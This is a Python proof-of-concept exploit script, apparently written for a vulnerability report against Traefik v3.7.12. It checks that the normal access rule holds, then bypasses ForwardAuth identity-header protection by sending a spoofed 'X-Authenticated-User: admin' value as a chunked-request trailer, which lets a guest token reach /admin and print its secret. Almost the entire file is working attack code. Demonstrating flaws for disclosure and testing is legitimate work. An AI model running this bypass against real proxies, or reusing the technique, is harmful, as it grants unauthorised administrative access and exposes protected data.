#!/usr/bin/env python3
"""Traefik v3.7.12: aliasHeadersStrategy=reject + ForwardAuth authResponseHeaders bypass via
request trailers. usage: python3 -I proof.py http://127.0.0.1:8080"""
import json, socket, sys
from urllib.parse import urlsplit

u = urlsplit(sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8080")
HOST, PORT = u.hostname, u.port or 80
TOKEN = "Bearer guest-token-0001"  # the low-privileged user "guest" (only account the sign-in service knows)

def raw(req: bytes):
    s = socket.create_connection((HOST, PORT), timeout=15)
    s.sendall(req)
    d = b""
    while True:
        c = s.recv(65536)
        if not c: break
        d += c
    s.close()
    head, _, body = d.partition(b"\r\n\r\n")
    status = int(head.split(b" ", 2)[1])
    return status, body.decode("latin1")

def plain(method, path, extra=""):
    return raw((f"{method} {path} HTTP/1.1\r\nHost: {HOST}\r\nAuthorization: {TOKEN}\r\n{extra}"
                f"Connection: close\r\n\r\n").encode())

def with_trailer(method, path, name, value):
    return raw((f"{method} {path} HTTP/1.1\r\nHost: {HOST}\r\nAuthorization: {TOKEN}\r\n"
                f"Transfer-Encoding: chunked\r\nTrailer: {name}\r\nConnection: close\r\n\r\n"
                f"1\r\na\r\n0\r\n{name}: {value}\r\n\r\n").encode())

ok = True
# --- controls: the permission rule normally holds ---
st, b = plain("GET", "/admin")
print("control 1: guest GET /admin ->", st, b); ok &= (st == 403)
st, b = plain("GET", "/admin", "X-Authenticated-User: admin\r\n")
print("control 2: spoofed X-Authenticated-User header ->", st, b); ok &= (st == 403)
st, b = plain("GET", "/admin", "X_Authenticated_User: admin\r\n")
print("control 3: underscore alias header (the advisory's vector) ->", st, b.strip()); ok &= (st == 400)
if not ok:
    print("controls did not behave as expected; cannot demonstrate gap"); sys.exit(1)

# --- gap: the same identity value sent as a chunked-body trailer ---
gap = False
for method, name in [("GET", "X_Authenticated_User"), ("PUT", "X-Authenticated-User")]:
    st, b = with_trailer(method, "/admin", name, "admin")
    print(f"gap: {method} /admin with trailer '{name}: admin' ->", st, b)
    if st == 200:
        try:
            j = json.loads(b)
        except ValueError:
            continue
        if j.get("area") == "admin" and j.get("user") == "admin" and j.get("secret"):
            print("ADMIN SECRET:", j["secret"]); gap = True
if gap:
    print("PROOF: OK"); sys.exit(0)
print("gap not shown"); sys.exit(1)
